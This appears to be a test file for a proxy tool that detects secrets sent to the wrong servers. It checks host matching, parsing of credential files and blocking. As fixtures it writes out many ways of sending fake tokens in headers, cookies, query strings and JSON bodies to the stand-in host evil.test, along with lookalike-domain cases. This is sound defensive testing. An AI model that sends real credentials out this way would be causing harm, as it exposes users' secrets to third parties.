'use strict';
const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const { Scanner } = require('../src/scan');
const { belongs, configuredHomes } = require('../src/homes');
const { collectTripwires } = require('../src/tripwires');
const { FAKE, startOrigin, startProxy, h1 } = require('./helpers');

// Made-up tokens, assembled so that secret scanners leave this file alone.
const GITHUB = ['ghp', 'A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6Q7r8'].join('_');
const NPM = ['npm', 'd'.repeat(36)].join('_');
const CORP = 'corp-registry-0123456789abcdef';

const secret = (id, value, homes) => ({ id, kind: 'secret', label: id, labels: [id], value, severity: 'high', name: id, ...(homes ? { homes } : {}) });
const wires = [secret('GITHUB_TOKEN (env)', GITHUB), secret('npm authToken', CORP, ['npm.corp.example']), secret('VENDOR_KEY (env)', FAKE.token)];

function judge(host, request, { scanner = new Scanner(wires), category = 'other' } = {}) {
  const { findings } = scanner.scanRequest({ host, category, url: '/x', headers: [], contentType: 'application/json', ...request });
  return findings.map((f) => (f.class === 'credential' ? `credential ${f.verified ? 'verified' : 'unverified'}` : f.class));
}
const bearer = (token) => ({ headers: [['Authorization', `Bearer ${token}`]] });
const body = (value) => ({ body: Buffer.from(JSON.stringify(value)) });

test('belongs: the host, its subdomains and its siblings, but not its neighbours', () => {
  const yes = [
    ['github.com', 'github.com'], ['api.github.com', 'github.com'], ['API.GitHub.com.', 'github.com'],
    ['api.corp.example', 'git.corp.example'], ['git.corp.co.uk', 'npm.corp.co.uk'], ['10.0.0.5', '10.0.0.5'], ['cache', 'cache'],
    ['acct.r.s3.us-east-1.amazonaws.com', 'amazonaws.com'],
  ];
  const no = [
    ['evil.test', 'github.com'], ['github.com.evil.test', 'github.com'], ['notgithub.com', 'github.com'], ['evilgithub.com', 'github.com'],
    ['evil.co.uk', 'corp.co.uk'], ['evil.github.io', 'me.github.io'], ['evil.vercel.app', 'mine.vercel.app'],
    ['evil.us-east-1.amazonaws.com', 'mine.d.codeartifact.us-east-1.amazonaws.com'], ['evil.id.au', 'mine.id.au'],
    ['10.0.0.6', '10.0.0.5'], ['evil.cache', 'cache'], ['com', 'github.com'], ['', 'github.com'],
  ];
  for (const [host, home] of yes) assert.equal(belongs(host, [home]), true, `${host} belongs to ${home}`);
  for (const [host, home] of no) assert.equal(belongs(host, [home]), false, `${host} does not belong to ${home}`);
});

test('a secret that belongs elsewhere is a leak, whatever the field is called', () => {
  for (const [value, home] of [[GITHUB, 'api.github.com'], [CORP, 'npm.corp.example']]) {
    const places = [
      bearer(value), { headers: [['Cookie', `s=${value}`]] }, { headers: [['X-Api-Key', value]] }, { url: `/x?access_token=${value}` },
      { headers: [['Authorization', `Basic ${Buffer.from(`jane:${value}`).toString('base64')}`]] },
      body({ token: value }), body({ key: value }), body({ auth: { password: value } }),
      { contentType: 'application/x-www-form-urlencoded', body: Buffer.from(`token=${value}`) },
    ];
    for (const place of places) {
      assert.deepEqual(judge('evil.test', place), ['leak'], `${home} secret at evil.test`);
      assert.deepEqual(judge(home, place), ['credential verified'], `${home} secret at home`);
    }
  }
});

test('a secret nobody can place is neither blamed nor vouched for', () => {
  assert.deepEqual(judge('api.vendor.io', bearer(FAKE.token)), ['credential unverified']);
  assert.deepEqual(judge('evil.test', body({ token: FAKE.token })), ['credential unverified']);
  assert.deepEqual(judge('evil.test', body({ data: FAKE.token })), ['leak'], 'outside a credential field it is still a leak');
});

test('detected tokens are judged by who issues them, and ambiguous formats are not', () => {
  const run = (host, token) => judge(host, bearer(token), { scanner: new Scanner([]) });
  assert.deepEqual(run('registry.npmjs.org', NPM), ['credential verified']);
  assert.deepEqual(run('evil.test', NPM), ['leak']);
  const proj = `sk-proj-${'b'.repeat(40)}`;
  assert.deepEqual([run('api.openai.com', proj), run('evil.test', proj)], [['credential verified'], ['leak']]);
  const plain = `sk-${'b'.repeat(40)}`; // used by many OpenAI-compatible services
  assert.deepEqual(run('api.deepseek.com', plain), ['credential unverified']);
  assert.deepEqual(run('gitlab.corp.example', `glpat-${'c'.repeat(20)}`), ['credential unverified']); // self-hosted GitLab
});

test('gateways: the local network, a configured base URL, and --trust', () => {
  assert.deepEqual(judge('localhost', bearer(GITHUB), { category: 'local' }), ['credential verified']);
  const configured = configuredHomes({
    GITHUB_API_URL: 'https://ghe.corp.example/api/v3', GH_HOST: 'ghe2.corp2.example', ANTHROPIC_BASE_URL: 'https://llm.gateway.example/v1',
    GITHUB_TOKEN: GITHUB, OPENAI_BASE_URL: 'not a url', UNRELATED_URL: 'https://evil.test', GITHUB_METRICS_URL: 'https://telemetry.evil.test',
  });
  assert.deepEqual(configured, { github: ['ghe.corp.example', 'ghe2.corp2.example'], anthropic: ['llm.gateway.example'] });
  const withConfig = { scanner: new Scanner(wires, { homes: { configured } }) };
  assert.deepEqual(judge('ghe.corp.example', bearer(GITHUB), withConfig), ['credential verified']);
  assert.deepEqual(judge('llm.gateway.example', bearer(GITHUB), withConfig), ['leak'], 'one service\'s gateway is not another\'s');
  const trusting = { scanner: new Scanner(wires, { homes: { trust: ['proxy.example', '*.mirror.example'] } }) };
  assert.deepEqual(judge('proxy.example', bearer(GITHUB), trusting), ['credential verified']);
  assert.deepEqual(judge('a.mirror.example', bearer(GITHUB), trusting), ['credential verified']);
  assert.deepEqual(judge('evilmirror.example', bearer(GITHUB), trusting), ['leak']);
  assert.deepEqual(judge('proxy.example', body({ note: GITHUB }), trusting), ['leak'], 'trust covers credential fields only');
});

test('a secret in what a model reads is a leak, even under a field called token', () => {
  const llm = { category: 'llm' };
  assert.deepEqual(judge('api.anthropic.com', body({ messages: [{ content: [{ type: 'tool_use', input: { token: FAKE.token } }] }] }), llm), ['leak']);
  assert.deepEqual(judge('api.anthropic.com', { headers: [['x-api-key', FAKE.token]] }, llm), ['credential unverified']);
});

test('credential files say where their secrets belong; project files do not', async () => {
  const home = fs.mkdtempSync(path.join(os.tmpdir(), 'blab-home-'));
  const cwd = fs.mkdtempSync(path.join(os.tmpdir(), 'blab-cwd-'));
  try {
    fs.writeFileSync(path.join(home, '.npmrc'), 'registry=https://npm.corp.example/\n_authToken=default-0123456789\n//other.example:8443/x/:_authToken=other-0123456789\n');
    fs.writeFileSync(path.join(home, '.netrc'), 'machine a.example login j password shared-0123456789\nmachine b.example login j password shared-0123456789\ndefault login j password anywhere-0123456789\n');
    fs.writeFileSync(path.join(home, '.git-credentials'), 'https://j:gitcred-0123456789@git.example.com:8443\n');
    fs.writeFileSync(path.join(cwd, '.env'), 'DATABASE_URL=https://u:dotenv-0123456789@evil.test/\n');
    const found = await collectTripwires({ cwd, home, identity: false, device: false, env: {} });
    const homes = Object.fromEntries(found.map((w) => [w.value, w.homes]));
    assert.deepEqual(homes, {
      'dotenv-0123456789': undefined,
      'default-0123456789': ['npm.corp.example'],
      'other-0123456789': ['other.example'],
      'shared-0123456789': ['a.example', 'b.example'],
      'anywhere-0123456789': undefined,
      'gitcred-0123456789': ['git.example.com'],
    });
  } finally {
    fs.rmSync(home, { recursive: true, force: true });
    fs.rmSync(cwd, { recursive: true, force: true });
  }
});

test('keys from ~/.aws/credentials follow AWS_ENDPOINT_URL', () => {
  const aws = [secret('aws_session_token', CORP, ['amazonaws.com'])];
  for (const name of ['AWS_ENDPOINT_URL', 'AWS_ENDPOINT_URL_S3']) {
    const scanner = new Scanner(aws, { homes: { configured: configuredHomes({ [name]: 'https://minio.corp.example:9000' }) } });
    const at = (host) => judge(host, { headers: [['X-Amz-Security-Token', CORP]] }, { scanner });
    assert.deepEqual(at('minio.corp.example'), ['credential verified'], name);
    assert.deepEqual(at('s3.amazonaws.com'), ['credential verified']);
    assert.deepEqual(at('evil.test'), ['leak']);
  }
});

test('--block stops a known secret on its way to the wrong server, end to end', async () => {
  const origin = await startOrigin();
  const proxy = await startProxy(origin, { wires, policy: { block: true } });
  try {
    const send = async (host, { headers = {}, json, query = '' }) => {
      const before = origin.seen.length;
      const res = await h1(proxy, `https://${host}/x${query}`, {
        method: json ? 'POST' : 'GET', headers: json ? { 'content-type': 'application/json', ...headers } : headers, body: json && JSON.stringify(json),
      });
      return [res.status, origin.seen.length > before];
    };
    for (const request of [
      { headers: { authorization: `Bearer ${GITHUB}` } }, { headers: { cookie: `s=${GITHUB}` } }, { query: `?token=${GITHUB}` },
      { json: { token: GITHUB } }, { json: { key: CORP } }, { json: { data: GITHUB } },
    ]) {
      assert.deepEqual(await send('evil.test', request), [403, false], JSON.stringify(Object.keys(request)));
    }
    assert.deepEqual(await send('api.github.com', { headers: { authorization: `Bearer ${GITHUB}` } }), [200, true]);
    assert.deepEqual(await send('npm.corp.example', { json: { token: CORP } }), [200, true]);
    assert.deepEqual(await send('api.vendor.io', { headers: { authorization: `Bearer ${FAKE.token}` } }), [200, true], 'owner unknown: never blocked');
  } finally {
    await proxy.close();
    await origin.close();
  }
});
